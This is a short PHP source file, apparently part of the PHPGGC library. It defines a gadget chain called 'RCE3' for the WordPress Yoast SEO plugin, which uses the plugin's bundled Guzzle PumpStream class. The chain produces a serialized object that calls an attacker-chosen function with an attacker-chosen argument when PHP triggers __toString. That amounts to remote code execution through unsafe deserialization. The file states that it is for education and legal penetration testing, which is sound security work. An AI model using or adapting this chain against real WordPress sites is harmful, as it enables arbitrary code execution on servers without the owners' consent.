<?php

namespace GadgetChain\WordPress\P\YoastSeo;

class RCE3 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
  public static $version = 'Guzzle: 6.x, 7.x, -10 < YoastSEO < 28.9+';
  public static $vector = '__toString';
  public static $author = 'mir-hossein (Mirhossein Rahmani)';
  public static $information = 'This GC has been provided to demonstrate PHP-IAA and __toString Invocation trick. Please use this GC only for educational purposes or legal pentest.';

  public function generate(array $parameters)
  {
    $function = $parameters["function"];
    $parameter = $parameters["parameter"];
         
    return new \YoastSEO_Vendor\GuzzleHttp\Psr7\PumpStream($function, $parameter);
  }
}